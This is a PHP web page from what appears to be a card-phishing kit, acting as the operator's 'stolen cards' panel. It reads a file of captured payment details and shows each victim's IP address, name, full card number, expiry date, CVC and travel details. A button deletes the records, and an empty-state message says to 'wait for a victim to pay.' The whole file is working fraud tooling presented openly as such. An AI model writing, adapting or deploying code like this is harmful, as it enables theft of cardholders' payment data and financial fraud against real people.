<?php
// Your secret page: lists every card that has been saved
$cards = @file(__DIR__ . '/cards.txt', FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
if (isset($_GET['clear']) && $cards) { @unlink(__DIR__ . '/cards.txt'); $cards = []; }
?>
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Your stolen cards</title>
<style>
  * { margin:0; padding:0; box-sizing:border-box; font-family:"Segoe UI",Arial,sans-serif; }
  body { background:#1c1f24; color:#eee; padding:24px; }
  h1 { color:#4da3ff; margin-bottom:16px; }
  .meta { color:#9aa0a6; margin-bottom:24px; }
  table { width:100%; border-collapse:collapse; background:#262a31; border-radius:8px; overflow:hidden; }
  th, td { text-align:left; padding:12px 16px; font-size:14px; border-bottom:1px solid #333842; }
  th { background:#0057D2; color:#fff; }
  td.num { font-family:Consolas,monospace; letter-spacing:1px; }
  .empty { color:#9aa0a6; padding:20px 0; }
  button { background:#e74c3c; color:#fff; border:none; padding:10px 18px; border-radius:6px; cursor:pointer; margin-bottom:20px; font-size:14px; }
</style>
</head>
<body>
<h1>💳 Saved credit cards</h1>
<div class="meta">Total: <?= count($cards) ?> card<?= count($cards)===1?'':'s' ?> captured</div>
<?php if ($cards): ?>
<button onclick="location.href='view.php?clear=1'">Clear all</button>
<table>
  <tr><th>Date</th><th>IP</th><th>Name</th><th>Card number</th><th>Expiry</th><th>CVC</th><th>Destination</th><th>Dates</th></tr>
  <?php foreach (array_reverse($cards) as $c): // newest first
      $p = preg_split('/ \| /', $c); ?>
  <tr>
    <td><?= htmlspecialchars($p[0] ?? '') ?></td>
    <td><?= htmlspecialchars($p[1] ?? '') ?></td>
    <td><?= htmlspecialchars($p[2] ?? '') ?></td>
    <td class="num"><?= htmlspecialchars($p[3] ?? '') ?></td>
    <td class="num"><?= htmlspecialchars($p[4] ?? '') ?></td>
    <td class="num"><?= htmlspecialchars($p[5] ?? '') ?></td>
    <td><?= htmlspecialchars($p[6] ?? '') ?></td>
    <td><?= htmlspecialchars($p[7] ?? '') ?></td>
  </tr>
  <?php endforeach; ?>
</table>
<?php else: ?>
<div class="empty">No cards saved yet. Wait for a victim to pay.</div>
<?php endif; ?>
</body>
</html>
